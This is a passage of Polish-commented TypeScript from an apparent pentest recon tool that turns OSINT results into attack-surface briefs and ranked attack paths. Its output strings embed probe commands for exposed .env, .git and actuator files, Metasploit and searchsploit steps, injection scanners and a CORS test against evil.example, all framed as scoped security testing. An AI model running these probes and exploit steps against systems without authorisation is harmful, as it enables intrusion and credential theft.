  lines.push(line("Shodan InternetDB (porty/CPE)", ports > 0 || (f.cpes?.length || 0) > 0, ports > 0 ? `${ports} portów (${f.openPorts!.slice(0, 20).join(", ")}${ports > 20 ? " …" : ""}) · źródło: ${portSrc}${f.cpes?.length ? ` · ${f.cpes.length} CPE` : ""}` : "brak portów/CPE w odpowiedzi (host niewidziany w Shodanie lub 404)"));
  lines.push(line("URLScan.io (historia + Wappalyzer)", f.urlscanScans !== undefined, f.urlscanScans !== undefined ? `${f.urlscanScans} skanów${f.urlscanTech?.length ? ` · ${f.urlscanTech.length} technologii` : ""}${f.urlscanServers?.length ? ` · serwery: ${f.urlscanServers.slice(0, 5).join(", ")}` : ""}` : "brak skanów lub API niedostępne (limit/CORS) — sprawdź link urlscan.io ręcznie"));
  lines.push(line("GreyNoise Community (reputacja IP)", !!f.greynoise, f.greynoise ? `${f.greynoise.classification || "brak klasyfikacji"}${f.greynoise.name ? ` · ${f.greynoise.name}` : ""}${f.greynoise.lastSeen ? ` · ostatnio ${String(f.greynoise.lastSeen).slice(0, 10)}` : ""}` : "brak odpowiedzi/limitu — sprawdź viz.greynoise.io"));
  const otxOk = f.otxPulses !== undefined || f.otxPassiveCount !== undefined || f.otxUrlCount !== undefined || f.otxHttpCount !== undefined;
  lines.push(line("AlienVault OTX (pulsy/passive DNS/HTTP)", otxOk, otxOk ? `${f.otxPulses ?? 0} pulsów · passive DNS: ${f.otxPassiveCount ?? 0} · URL-e: ${f.otxUrlCount ?? 0} · skany HTTP: ${f.otxHttpCount ?? 0}` : "brak danych OTX (endpointy mogą wymagać klucza/limit)"));
  lines.push(line("Certyfikaty CT (crt.sh/certspotter)", f.certCount !== undefined, f.certCount !== undefined ? `${f.certCount} certyfikatów · issuery: ${(f.certIssuers || []).slice(0, 4).join(", ") || "—"}` : "brak odpowiedzi CT"));
  lines.push(line("Nagłówki HTTP / HTML / WhatWeb", !!(f.httpHeaders || f.serverHeader || f.poweredBy || f.httpTitle), [f.httpTitle ? `title: ${f.httpTitle.slice(0, 60)}` : "", f.serverHeader ? `server: ${f.serverHeader}` : "", f.poweredBy ? `x-powered-by: ${f.poweredBy}` : "", f.securityScore !== undefined ? `nagłówki bezp.: ${f.securityScore}%` : ""].filter(Boolean).join(" · ") || "brak odpowiedzi HTTP (host może nie mieć strony na 80/443)"));
  lines.push(line("Wrażliwe ścieżki/pliki (walidacja treści przez proxy CORS)", Boolean(f.exposures?.length), f.exposures?.length ? `${f.exposures.length} potwierdzonych ekspozycji: ${f.exposures.slice(0, 8).map(e => `${e.path} [${e.severity}]`).join(", ")}${f.exposures.length > 8 ? " …" : ""}` : "brak potwierdzonych ekspozycji (lub proxy CORS niedostępne) — potwierdź ręcznie curl/Burp dla .git/.env/backupów/actuator"));
  lines.push(line("Analiza JS i podstron same-origin", Boolean(f.pageInfo?.jsFiles?.length || f.pageInfo?.subpages?.length), f.pageInfo?.jsFiles?.length || f.pageInfo?.subpages?.length ? `${f.pageInfo?.jsFiles?.length || 0} plików JS · ${f.pageInfo?.params?.length || 0} parametrów · ${f.pageInfo?.subpages?.length || 0} podstron · ${f.pageInfo?.jsLibraries?.length || 0} bibliotek z wersją` : "brak pobranych plików JS/podstron (proxy CORS lub brak same-origin assetów) — użyj katany/Burpa"));
  lines.push(line("Technologie / wersje (fingerprint)", (f.technologies?.length || 0) > 0, f.technologies?.length ? `${f.technologies.length} komponentów: ${uniq(f.technologies.map(t => `${t.name}${t.version ? ` ${t.version}` : ""}`)).slice(0, 12).join(", ")}${f.technologies.length > 12 ? " …" : ""}` : "brak wykrytych technologii — sprawdź whatweb/nmap -sV ręcznie"));
  const cveCount = f.cves?.length || 0;
  lines.push(line("CVE (NVD / CIRCL / CVE.org / OSV / GitHub)", cveCount > 0 || (f.cveDetails?.length || 0) > 0, cveCount > 0 ? `${cveCount} CVE${f.kevCves?.length ? ` · ${f.kevCves.length} KEV` : ""}${f.epssMax !== undefined ? ` · max EPSS ${(f.epssMax * 100).toFixed(1)}%` : ""}${Object.keys(f.exploitPoCs || {}).length ? ` · PoC dla ${Object.keys(f.exploitPoCs || {}).length} CVE` : ""}` : "brak dopasowanych CVE (brak CPE/wersji albo API NVD/CIRCL bez odpowiedzi — CPE wymaga wersji)"));
  lines.push(line("OSV.dev (npm/PyPI/Packagist/RubyGems/Maven)", (f.osvChecked || 0) > 0, (f.osvChecked || 0) > 0 ? `${f.osvChecked} pakietów w wersjach sprawdzonych · podatności: ${f.osvFindings?.length || 0}${f.osvFindings?.length ? ` (${uniq(f.osvFindings.map(x => x.id)).slice(0, 8).join(", ")}${uniq(f.osvFindings.map(x => x.id)).length > 8 ? " …" : ""})` : " — brak dopasowań dla tych wersji"}` : "brak mapowań technologia→pakiet (wersja nieujawniona lub nazwa poza mapą) — sprawdź OSV.dev ręcznie"));
  if (Object.keys(f.productCves || {}).length) lines.push(line("CIRCL (dopasowanie produktowe bez wersji)", true, `${Object.values(f.productCves || {}).reduce((n, v) => n + v.length, 0)} CVE dla ${Object.keys(f.productCves || {}).length} produktów — lista może obejmować inne wersje; traktuj jako wskazówkę do ręcznej weryfikacji`));
  lines.push(line("CISA KEV (feed JSON)", (f.kevFeedCount || 0) > 0, f.kevFeedCount ? `feed załadowany: ${f.kevFeedCount} CVE${f.kevCves?.length ? ` · dopasowane: ${f.kevCves.join(", ")}` : " · brak dopasowań w wykrytych CVE"}` : "feed niezaładowany (CORS/sieć) — KEV z CIRCL/NVD, jeśli dostępne"));
  lines.push(line("End-of-Life (endoflife.date)", !!(f.eolStatus?.length), f.eolStatus?.length ? `${f.eolStatus.filter(e => !e.supported).length} po EOL z ${f.eolStatus.length} sprawdzonych` : "brak dopasowanych cykli wersji"));
  lines.push(line("BGP / RIPEstat / RDAP", !!(f.asn || f.nameservers?.length || f.rpkiStatus), [f.asn ? `AS${asnNumber(f.asn)}${f.asnName ? ` ${f.asnName}` : ""}` : "", f.nameservers?.length ? `NS: ${f.nameservers.slice(0, 3).join(", ")}` : "", f.dnsblCounts ? `DNSBL ${f.dnsblCounts.listed}/${f.dnsblCounts.total}` : "", f.rpkiStatus ? `RPKI ${f.rpkiStatus}` : ""].filter(Boolean).join(" · ") || "brak danych" ));
  lines.push("Wszystkie użyte źródła są publiczne i bezkluczowe (mogą mieć limity 429/CORS). ⚠️ Brak wyniku źródła nie oznacza braku podatności — potwierdź krytyczne ustalenia ręcznie (nmap -sV, whatweb, curl, Burp) i ponów skan, jeśli API było chwilowo niedostępne.");
  return lines.join("\n");
}
/** Zwięzły brief operacyjny dla pentestera: co wiemy o celu, co to znaczy i od czego zacząć. */
function attackSurfaceBrief(f: Facts): string {
  const lines: string[] = [];
  const target = [f.hostname, f.ip].filter(Boolean).join(" / ") || "cel";
  lines.push(`• Tożsamość celu: ${target}${f.ptr ? ` · PTR: ${f.ptr}` : ""}${f.baseDomain ? ` · domena bazowa: ${f.baseDomain}` : ""}. Traktuj nazwę i IP jako jeden organizm: testuj też sąsiednie hosty z CT/URLScan/reverse IP, jeśli mieszczą się w RoE.`);
  const net = [f.asn ? `AS${asnNumber(f.asn)}${f.asnName ? ` (${f.asnName})` : ""}` : "", f.org && f.org !== f.asnName ? `org: ${f.org}` : "", f.prefix ? `prefiks ${f.prefix}` : "", f.country ? `kraj: ${f.country}` : "", f.isp ? `ISP: ${f.isp}` : ""].filter(Boolean);
  if (net.length) lines.push(`• Warstwa sieciowa: ${net.join(" · ")}.${f.rpkiStatus ? ` RPKI: ${f.rpkiStatus}.` : ""}${f.bgpOrigins?.length ? ` Originy BGP: ${f.bgpOrigins.slice(0, 4).join(", ")}${f.bgpMoas ? " (MOAS — sprawdź, czy to planowane multi-homing)" : ""}.` : ""} Wykorzystaj to do zrozumienia zasięgu (CDN vs origin, hosting współdzielony).`);
  const edge = [f.waf ? `WAF: ${f.waf}` : "", f.edgeProvider ? `CDN/edge: ${f.edgeProvider}` : "", f.dnsProvider ? `DNS: ${f.dnsProvider}` : "", f.reverseIpCount !== undefined ? `reverse IP: ${f.reverseIpCount} domen` : ""].filter(Boolean);
  if (edge.length) lines.push(`• Warstwa brzegowa: ${edge.join(" · ")}. Przy WAF/CDN szukaj bezpośredniego originu (historyczne DNS/CT, subdomeny, certyfikaty) i testuj go tylko w zakresie; porównuj odpowiedzi z CDN.`);
  const tech = uniq((f.technologies || []).map(t => `${t.name}${t.version ? ` ${t.version}` : ""}`));
  if (tech.length) {
    const withVer = tech.filter(t => /\s\d/.test(t)).length;
    const eol = (f.eolStatus || []).filter(e => !e.supported).length;
    lines.push(`• Aplikacje i wersje (${tech.length} komponentów, ${withVer} z wersją): ${tech.slice(0, 20).join(", ")}${tech.length > 20 ? " …" : ""}.${eol ? ` 🔴 ${eol} po EOL — traktuj jako nienaprawialne i priorytetowe do testu.` : ""} Wersje z bannera to hipotezy: potwierdź drugim źródłem (nmap -sV, whatweb, changelog/readme, odpowiedź aplikacji).`);
  } else {
    lines.push("• Aplikacje i wersje: brak fingerprintu w źródłach pasywnych — wykonaj whatweb/nmap -sV i przejrzyj nagłówki Server/X-Powered-By oraz pliki JS (wersje bibliotek w ?ver=).");
  }
  const cves = f.cveDetails || [];
  if (cves.length || f.cves?.length) {
    const crit = cves.filter(c => (c.cvss || 0) >= 9 || c.kev).length;
    const withPoc = Object.entries(f.exploitPoCs || {}).filter(([, v]) => v.length).map(([id]) => id);
    const verPoc = Object.values(f.versionExploits || {}).filter(v => v.length).length;
    const verTechCves = (f.technologies || []).filter(t => t.version && (f.versionExploits?.[`${t.name} ${t.version}`.toLowerCase()]?.length || 0) > 0).flatMap(t => techCveIds(f, t));
    const matchedIds = uniq([
      ...(f.cveDetails || []).map(c => c.id.toUpperCase()).filter(id => (f.exploitPoCs?.[id]?.length || 0) > 0),
      ...Object.values(f.cpeCves || {}).flat().map(x => x.toUpperCase()).filter(id => (f.exploitPoCs?.[id]?.length || 0) > 0),
      ...verTechCves,
    ]);
    lines.push(`• Podatności: ${f.cves?.length || cves.length} CVE · KEV ${f.kevCves?.length || 0} · krytyczne CVSS≥9: ${crit}${f.epssMax !== undefined ? ` · max EPSS ${(f.epssMax * 100).toFixed(1)}% (${f.epssCve || "?"})` : ""}${f.osvFindings?.length ? ` · OSV.dev: ${f.osvFindings.length} podatności pakietów (${f.osvChecked || 0} sprawdzonych wersji)` : ""}. Zweryfikowane linki PoC: ${withPoc.length ? withPoc.slice(0, 10).join(", ") : "brak w tym skanie"}${verPoc ? ` · exploity dopasowane do wersji: ${verPoc} wersji` : ""}${matchedIds.length ? ` · CVE z gotowym PoC do pobrania (Exploit-DB/GitHub/MSF): ${matchedIds.slice(0, 8).join(", ")}` : ""}. Kolejność: KEV → CVSS≥9 z PoC → CVE dopasowane do wykrytej wersji aplikacji → pozostałe CVE z EPSS; najpierw potwierdź wersję, potem odtwórz payload 1:1 w Repeaterze (Burp → Proxy → Intercept → Repeater, zapisz żądanie, wstrzyknij payload z Exploit-DB/searchsploit, porównaj odpowiedź/czas). W sekcjach „CVE dopasowane do aplikacji” i „Exploit matrix” każdy wiersz ma link ⤓ do pobrania, 🔎 wyszukiwarki i ⌨️ komendę msfconsole/searchsploit.`);
  } else {
    lines.push(`• Podatności: brak dopasowanych CVE w źródłach pasywnych (często brak CPE/wersji)${f.osvFindings?.length ? `; OSV.dev zwróciło jednak ${f.osvFindings.length} podatności pakietów — sprawdź kartę OSV.dev` : ""}. To nie dowód bezpieczeństwa — potwierdź wersje i sprawdź NVD/CIRCL/OSV/EDB ręcznie.`);
  }
  const ports = f.portDetails || [];
  if (ports.length || f.openPorts?.length) {
    const line = ports.slice(0, 15).map(p => `${p.port}/${p.service}${p.product ? ` (${p.product}${p.version ? ` ${p.version}` : ""})` : ""}`).join(", ") || (f.openPorts || []).slice(0, 20).join(", ");
    const critP = ports.filter(p => portInfo(p.port).risk === "critical").length;
    const highP = ports.filter(p => portInfo(p.port).risk === "high").length;
    lines.push(`• Ekspozycja sieciowa: ${f.openPorts?.length || ports.length} portów${critP || highP ? ` (krytyczne: ${critP}, wysokie: ${highP})` : ""}: ${line}${f.openPorts && f.openPorts.length > 20 ? " …" : ""}. Dla portów krytycznych/wysokich najpierw bezpieczny banner (nmap -sV), potem sprawdzenie auth wyłącznie kontem testowym; anonimowy dostęp do bazy/API = natychmiastowa eskalacja.`);
  } else {
    lines.push("• Ekspozycja sieciowa: brak portów z Shodana/InternetDB — potwierdź nmap -sV na znanych portach (80/443, 22, 3389) i sprawdź, czy host nie jest za CDN/filtrowany.");
  }
  if (f.urlscanPorts?.length) lines.push(`• Porty z historycznych URL-ów (URLScan): ${f.urlscanPorts.slice(0, 12).map(p => `${p.port}/${p.scheme} (${p.count}×)`).join(", ")}. To ślady starych paneli/API — zweryfikuj aktualną dostępność (nmap -sV -p ${f.urlscanPorts.slice(0, 10).map(p => p.port).join(",")}) i nie zakładaj, że port nadal odpowiada.`);
  const web = [f.httpTitle ? `tytuł „${f.httpTitle}”` : "", f.serverHeader ? `Server: ${f.serverHeader}` : "", f.poweredBy ? `X-Powered-By: ${f.poweredBy}` : "", f.securityScore !== undefined ? `nagłówki bezp.: ${f.securityScore}%` : "", f.httpFinalUrl ? `finalny URL: ${f.httpFinalUrl}` : ""].filter(Boolean);
  if (web.length) lines.push(`• Warstwa web: ${web.join(" · ")}.${f.httpMethods?.length ? ` Metody HTTP: ${f.httpMethods.join(", ")}.` : ""}${f.openAdminPanels?.length ? ` ⚠️ Panele/Logowania: ${f.openAdminPanels.slice(0, 8).join(", ")}.` : ""}${f.pageInfo?.endpoints?.length ? ` Endpointy z JS: ${f.pageInfo.endpoints.length}.` : ""}${f.pageInfo?.forms ? ` Formularze: ${f.pageInfo.forms} (z hasłem: ${f.pageInfo.passwordForms || 0}).` : ""}${f.corsIssues?.length ? ` CORS: ${f.corsIssues.length} problemów.` : ""}${f.htmlSecrets?.length ? ` 🔴 Sekrety w HTML: ${f.htmlSecrets.length}.` : ""} Mapuj w Burpie (Scope → crawl → Site map) i najpierw sprawdź autoryzację oraz sekrety. Dla każdego endpointu/formularza: przechwyć żądanie w Repeaterze, sprawdź czy wersja aplikacji pasuje do znanego exploitu (searchsploit), a następnie wstrzyknij payload 1:1 i obserwuj różnicę w odpowiedzi/czasie (blind/boolean-based) lub callback (Collaborator).`);
  if (f.exposures?.length) lines.push(`• 🚨 Ujawnione wrażliwe ścieżki/pliki (${f.exposures.length}, walidacja treści): ${f.exposures.slice(0, 8).map(e => `${e.path} [${e.severity}]`).join(", ")}${f.exposures.length > 8 ? " …" : ""}. Priorytet: potwierdź status w Burp Repeaterze/curl, zabezpiecz/zrotuj ujawnione sekrety i usuń artefakty z produkcji.`);
  if (f.pageInfo?.jsFiles?.length || f.pageInfo?.params?.length || f.pageInfo?.subpages?.length) lines.push(`• Głęboka analiza frontendu: ${[f.pageInfo?.jsFiles?.length ? `${f.pageInfo.jsFiles.length} plików JS` : "", f.pageInfo?.params?.length ? `${f.pageInfo.params.length} parametrów` : "", f.pageInfo?.jsLibraries?.length ? `biblioteki: ${f.pageInfo.jsLibraries.slice(0, 5).join(", ")}` : "", f.pageInfo?.subpages?.length ? `${f.pageInfo.subpages.length} podstron` : ""].filter(Boolean).join(" · ")}. Sprawdź endpointy w Autorize, parametry przez dalfox/commix (w RoE) i biblioteki w Retire.js/NVD.`);
  const infra = [f.certCount !== undefined ? `CT: ${f.certCount} certów${f.certExpired ? ` (wygasłe: ${f.certExpired})` : ""}` : "", f.takeoverDetails?.length ? `takeover: ${f.takeoverDetails.filter(d => d.state === "confirmed").length} potwierdzonych / ${f.takeoverDetails.filter(d => d.state === "dangling").length} dangling` : "", f.zoneTransfer?.length ? `AXFR: ${f.zoneTransfer.length} rekordów` : "", f.discoveredSubdomains?.length ? `subdomeny: ${f.discoveredSubdomains.length}` : "", f.waybackUrls?.length ? `Wayback: ${f.waybackUrls.length} URL-i` : "", f.urlscanScans !== undefined ? `URLScan: ${f.urlscanScans} skanów` : ""].filter(Boolean);
  if (infra.length) lines.push(`• Rekonesans infrastruktury: ${infra.join(" · ")}. Osierocone CNAME i delegacje NS to najszybsza droga do przejęcia; historyczne URL-e i subdomeny często ujawniają zapomniane panele i środowiska testowe.`);
  const mail = [f.spfPolicy ? `SPF: ${f.spfPolicy}` : "", f.dmarcPolicy ? `DMARC: ${f.dmarcPolicy}` : "", f.dkimSelectors?.length ? `DKIM: ${f.dkimSelectors.join(", ")}` : "", f.mtaStsFound ? "MTA-STS ✅" : "", f.caaChecked ? (f.caaRecords?.length ? `CAA: ${f.caaRecords.slice(0, 2).join("; ")}` : "CAA: brak") : ""].filter(Boolean);
  if (mail.length) lines.push(`• Poczta i domena: ${mail.join(" · ")}.${dmarcPolicyWeak(f) ? " Słaby/brak egzekwowania DMARC = możliwość spoofingu (test wysyłki tylko w RoE)." : ""}${f.caaChecked && !f.caaRecords?.length ? " Brak CAA = każdy publiczny CA może wystawić certyfikat dla domeny." : ""}${f.domainAgeDays !== undefined ? ` Wiek domeny: ${f.domainAgeDays} dni.` : ""}`);
  const intel = [f.otxPulses ? `OTX: ${f.otxPulses} pulsów` : "", f.greynoise?.classification ? `GreyNoise: ${f.greynoise.classification}` : "", f.dnsblListed?.length ? `DNSBL: ${f.dnsblListed.length} wpisów` : "", f.torRelay ? "Tor: tak" : "", f.riskScore !== undefined ? `risk score: ${f.riskScore}` : ""].filter(Boolean);
  if (intel.length) lines.push(`• Threat intel / reputacja: ${intel.join(" · ")}. To kontekst, nie dowód kompromitacji — koreluj z własnymi logami i datami; współdzielony hosting/VPN generuje false positives.`);
  lines.push("• Zasada pracy: dane pasywne wskazują gdzie patrzeć, nie zastępują testu. Dla każdego ustalenia zapisz: źródło, wersję/hipotezę, komendę/żądanie, czas, odpowiedź i wniosek. Pracuj wyłącznie w uzgodnionym zakresie (RoE), a pełne PoC uruchamiaj najpierw na kopii/labie.");
  return lines.join("\n");
}
/** Dynamiczne ścieżki ataku: dane z celu → hipoteza → narzędzie/komenda → użycie Burp → wymagany dowód. */
function attackPathsHtml(f: Facts): string {
  const host = f.hostname || f.ip || "<cel>";
  const paths: Array<{ score: number; html: string }> = [];
  const add = (score: number, title: string, data: string, hypothesis: string, tool: string, burp: string, evidence: string) => {
    paths.push({ score, html: `<b>${esc(title)}</b> — ${esc(data)}<br>&nbsp;&nbsp;🎯 <b>Hipoteza:</b> ${esc(hypothesis)}<br>&nbsp;&nbsp;🛠️ <b>Narzędzia / komendy:</b> ${esc(tool)}<br>&nbsp;&nbsp;🧰 <b>Burp:</b> ${esc(burp)}<br>&nbsp;&nbsp;📄 <b>Dowód:</b> ${esc(evidence)}` });
  };
  const conf = (f.takeoverDetails || []).filter(d => d.state === "confirmed");
  const dang = (f.takeoverDetails || []).filter(d => d.state === "dangling");
  if (conf.length) add(120, "Subdomain takeover — potwierdzony", conf.slice(0, 5).map(d => `${d.host}${d.service ? ` → ${d.service}` : ""}${d.evidence ? ` (${d.evidence})` : ""}`).join(", "), "Przejmujemy kontrolę nad treścią/osadzeniem usługi pod zaufaną subdomeną (phishing, kradzież cookies z domeny nadrzędnej, obejście allowlisty).", `dig +short CNAME <host> · curl -skL https://<host>/ · sprawdź panel usługi hostingowej (tylko własność/RoE)`, "Target → Scope + Site map: dodaj host, sprawdź cookies domeny nadrzędnej i nagłówki CORS; zrzut dowodu z datą.", "odpowiedź HTTP z treścią spoza celu + rekord CNAME wskazujący zwolnioną usługę");
  else if (dang.length) add(95, "Subdomain takeover — kandydaci (dangling CNAME)", dang.slice(0, 6).map(d => `${d.host}${d.cname ? ` → ${d.cname}` : ""}${d.service ? ` (${d.service})` : ""}`).join(", "), "Jeśli zasób w usłudze hostingowej jest zwolniony, można zarejestrować go i przejąć ruch/nazwę bez dotykania serwera celu.", "dig +short CNAME <host> · dig NXDOMAIN · porównaj z dokumentacją dostawcy (takeoverDocLink)", "Repeater: żądanie do hosta z Host: <host>; sprawdź, czy odpowiedź zawiera stronę parkingu/błąd usługi; porównaj z produkcją.", "CNAME do nieistniejącego zasobu + kontrolowany dowód własności (bez publikowania treści)");
  if (f.kevCves?.length || (f.cveDetails || []).some(c => (c.cvss || 0) >= 9 || (c.epss || 0) >= 0.5)) {
    const cves = (f.cveDetails || []).filter(c => c.kev || (c.cvss || 0) >= 9 || (c.epss || 0) >= 0.5).sort((a, b) => (b.kev ? 1 : 0) - (a.kev ? 1 : 0) || (b.cvss || 0) - (a.cvss || 0) || (b.epss || 0) - (a.epss || 0)).slice(0, 6);
    const pocBits: string[] = [];
    for (const c of cves) {
      const links = (f.exploitPoCs?.[c.id.toUpperCase()] || []).slice(0, 2);
      if (links.length) pocBits.push(`${c.id}: ${links.map(l => linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)).join(" / ")}`);
    }
    const pocHtml = pocBits.length ? `<br>&nbsp;&nbsp;✅ <b>Bezpośrednie PoC do pobrania:</b> ${pocBits.join(" · ")}` : "<br>&nbsp;&nbsp;🔎 <b>Brak zweryfikowanego PoC w tym skanie — wyszukaj:</b> " + cves.slice(0, 2).map(c => cveSearchLinksHtml(c.id)).join(" · ");
    const pathHtml = `<b>${esc("Eksploatacja podatnej aplikacji / CVE")}</b> — ${esc(cves.map(c => `${c.id}${c.kev ? " 🔥KEV" : ""}${c.cvss ? ` CVSS ${c.cvss}` : ""}${c.epss !== undefined ? ` EPSS ${(c.epss * 100).toFixed(1)}%` : ""}${c.title ? ` — ${c.title.slice(0, 120)}` : ""}`).join(" | "))}${pocHtml}<br>&nbsp;&nbsp;🎯 <b>Hipoteza:</b> ${esc("wykryta wersja jest podatna i osiągalna z sieci; KEV oznacza realne wykorzystanie w naturze, więc okno reakcji jest krótkie.")}<br>&nbsp;&nbsp;🛠️ <b>Narzędzia / komendy:</b> ${esc(`nmap -sV -p 80,443,<porty> ${host} · whatweb https://${host}/ · searchsploit <CVE> · msfconsole: search cve:<rrrr-nnnn> ; use <moduł> ; set RHOSTS ${host} ; check · nuclei -u https://${host} -id <CVE>`)}<br>&nbsp;&nbsp;🧰 <b>Burp:</b> ${esc("najpierw potwierdź wersję w nagłówku/odpowiedzi (HTTP history), potem Repeater 1:1 z payloadem z PoC; ruch modułu MSF przez proxy Burpa, aby zapisać żądanie; Intruder tylko na parametrze z PoC.")}<br>&nbsp;&nbsp;📄 <b>Dowód:</b> ${esc("żądanie + odpowiedź z Repeatera (czas, konto testowe) lub wynik check modułu; banner/plik potwierdzający wersję.")}`;
    paths.push({ score: 115, html: pathHtml });
  }
  if (f.exposures?.length) {
    const expList = f.exposures.slice(0, 5);
    add(105, `Ujawnione wrażliwe ścieżki/pliki (${f.exposures.length})`, expList.map(e => `${e.path} [${e.severity}] — ${e.title}`).join(" | ") + (f.exposures.length > 5 ? ` … +${f.exposures.length - 5}` : ""), "Publiczny artefakt (.git, .env, backup, actuator, phpinfo, panel) ujawnia kod, sekrety lub dane dostępowe i może prowadzić do przejęcia aplikacji albo danych.", `curl -skI https://${host}/.git/HEAD · curl -skI https://${host}/.env · curl -skI https://${host}/actuator/env`, "Repeater: GET na potwierdzoną ścieżkę — zapisz status, nagłówki i krótki zredagowany fragment; sprawdź dostęp bez uwierzytelnienia; nie pobieraj hurtowo baz/danych.", "odpowiedź z walidowanym artefaktem (zredagowany fragment + nagłówki) i potwierdzenie ścieżki w Repeaterze");
  }
  if (f.openAdminPanels?.length) add(82, "Publiczne panele administracyjne / logowania", f.openAdminPanels.slice(0, 10).join(", "), "Panel bez MFA/allowlisty IP lub ze słabą polityką haseł prowadzi do przejęcia konta uprzywilejowanego i dalszego ruchu bocznego.", `curl -skIL https://${host}/<panel> · nmap -sV -p <port> ${host} · whatweb <panel> · sprawdź wersję panelu i znane CVE`, "Proxy → Intercept logowania: metoda, HTTPS, token CSRF, komunikaty błędów (enumeracja), cookies, MFA/lockout; Sequencer dla tokenów sesyjnych; bez brute-force poza RoE.", "żądanie logowania i odpowiedź, dowód braku MFA/lockoutu, porównanie Set-Cookie przed/po logowaniu");
  const critP = (f.portDetails || []).filter(p => portInfo(p.port).risk === "critical");
  const highP = (f.portDetails || []).filter(p => portInfo(p.port).risk === "high");
  if (critP.length) add(86, "Krytycznie ryzykowne usługi na otwartych portach", critP.map(p => `${portLabel(p.port)}${p.product ? ` (${p.product}${p.version ? ` ${p.version}` : ""})` : ""}`).join(", "), "Anonimowy dostęp do API/bazy/monitoringu lub domyślne dane logowania mogą dać bezpośredni dostęp do danych lub wykonania kodu.", critP.slice(0, 6).map(p => `${PORT_COMMANDS[p.port] || PORT_TEST_HINTS[portInfo(p.port).category] || `curl -sk http://${host}:${p.port}/`}`.replace(/\{port\}/g, String(p.port)).replace(/\{host\}/g, host)).join(" · "), "dla portów HTTP: Repeater — GET /, /version, /metrics, API bez uwierzytelnienia; sprawdź nagłówki i treść odpowiedzi; zapisz dokładny URL i status.", "odpowiedź usługi bez uwierzytelnienia (status 200 + body/wersja) lub banner potwierdzający podatną wersję");
  else if (highP.length) add(60, "Usługi wysokiego ryzyka na otwartych portach", highP.slice(0, 10).map(p => portLabel(p.port)).join(", "), "Rozszerzona powierzchnia ataku — często nieaktualne usługi administracyjne lub zdalnego dostępu.", "nmap -sV -Pn -p <porty> " + host + " · ssh-audit / sslscan dla 22/443 · sprawdź wymaganie uwierzytelnienia bez brute-force", "dla HTTP: Repeater na banner i ścieżki administracyjne; dla pozostałych: zapisz banner z nmap jako dowód wersji.", "banner/wersja usługi + informacja, czy wymaga uwierzytelnienia");
  const eol = (f.eolStatus || []).filter(e => !e.supported);
  if (eol.length || (f.wpChecks || []).some(c => c.outdated)) {
    const items = [...eol.map(e => `${e.name} ${e.version}${e.eol ? ` (EOL ${e.eol})` : ""}`), ...(f.wpChecks || []).filter(c => c.outdated).map(c => `${c.kind} ${c.slug}: ${c.detected}${c.latest ? ` → ${c.latest}` : ""}`)];
    add(65, "Nieaktualne / po EOL komponenty", items.slice(0, 10).join(", "), "Brak poprawek bezpieczeństwa — znane CVE pozostają nienaprawione; wtyczki/motywy WordPress są częstym wektorem RCE/uploadu.", `potwierdź wersję (whatweb, /wp-includes/version.php, readme, changelog) · WPScan dla WP · searchsploit <komponent> <wersja>`, "Repeater/Intruder na ?ver= oraz ścieżki wtyczek; sprawdź /wp-json/wp/v2/users, /xmlrpc.php; payloady tylko z PoC dopasowanego do wersji.", "wersja komponentu z pliku/nagłówka + CVE/PoC dopasowane do tej wersji");
  }
  if (f.htmlSecrets?.length) add(76, "Sekrety / tokeny ujawnione w HTML", `${f.htmlSecrets.length} podejrzanych wartości (zredagowane w raporcie)`, "Aktywny klucz API, token lub dane dostępowe mogą dać dostęp do usług zewnętrznych bez łamania zabezpieczeń.", "grep/DevTools: znajdź wszystkie pliki JS/HTML z wartością · gitleaks na pobranych skryptach i source mapach", "HTTP history → filtr po fragmencie wartości; ustal, które odpowiedzi ujawniają sekret i czy jest używany po stronie klienta; nie loguj pełnej wartości.", "zredagowany fragment + lista URL-i + potwierdzenie, czy klucz jest aktywny (bez nadużycia)");
  if (f.corsIssues?.length) add(58, "Błędna konfiguracja CORS", f.corsIssues.slice(0, 4).join("; "), "Odbicie obcego Origin z credentials pozwala stronie atakującej czytać odpowiedzi API w kontekście ofiary.", `curl -skI -H 'Origin: https://evil.example' https://${host}/`, "Repeater: dodaj Origin: https://evil.example i Origin: null; sprawdź ACAO + ACAC; powtórz na endpointach API z pętli JS.", "odpowiedź z Access-Control-Allow-Origin odbijającym obcy Origin i Access-Control-Allow-Credentials: true");
  if (f.cookieIssues?.length) add(47, "Cookies bez flag / problemy sesji", f.cookieIssues.slice(0, 6).join("; "), "Brak Secure/HttpOnly/SameSite ułatwia kradzież sesji przez XSS/MITM lub CSRF; brak rotacji po logowaniu umożliwia session fixation.", `curl -skI https://${host}/ | grep -i set-cookie`, "Intercept logowania + HTTP history: porównaj Set-Cookie przed/po logowaniu i wylogowaniu; Sequencer dla losowości tokenu; Repeater z usuniętym/zmienionym cookie.", "para Set-Cookie przed/po + ocena flag i rotacji");
  if (f.pageInfo?.endpoints?.length || f.pageInfo?.forms || f.pageInfo?.params?.length) add(44, "Endpointy API, parametry i formularze ujawnione w JS/HTML", `${f.pageInfo?.endpoints?.length || 0} endpointów · ${f.pageInfo?.params?.length || 0} parametrów · ${f.pageInfo?.forms || 0} formularzy (z hasłem: ${f.pageInfo?.passwordForms || 0})${f.pageInfo?.subpages?.length ? ` · ${f.pageInfo.subpages.length} podstron` : ""}`, "Brak autoryzacji per obiekt (IDOR/BOLA), masowe przypisanie pól, XSS/wstrzyknięcia lub walidacja tylko po stronie klienta.", `katana -u https://${host}/ -js-crawl -depth 2 · dalfox url "<URL-z-parametrem-z-Burpa>" · commix --url="<URL-z-parametrem>" --batch`, "Autorize (sesja A/B) + Param Miner (ukryte parametry) + Repeater na każdy endpoint; testuj zmiany method/body/role; Collaborator/interactsh-client dla pól URL/webhook.", "odpowiedź z danymi obiektu B dla sesji A lub akceptacja nieoczekiwanego pola/metody");
  if ((f.openPorts || []).some(p => [22, 3389, 5900, 5985, 5986].includes(p))) add(55, "Zdalny dostęp (SSH/RDP/VNC/WinRM)", (f.openPorts || []).filter(p => [22, 3389, 5900, 5985, 5986].includes(p)).join(", ") + " TCP", "Publicznie wystawiony zdalny dostęp bywa celem credential stuffing, exploited CVE i ruchu bocznego po przejęciu konta.", `ssh-audit ${host} · nmap -sV -Pn -p 22,3389,5900,5985,5986 ${host} · rdp-sec-check/sslscan dla 3389`, "dla WinRM/HTTP: Repeater — sprawdź /wsman i wymaganie auth; nie wykonuj prób haseł poza kontami testowymi w RoE.", "banner/wersja + informacja o MFA/allowliście/NLA (bez prób brute-force)");
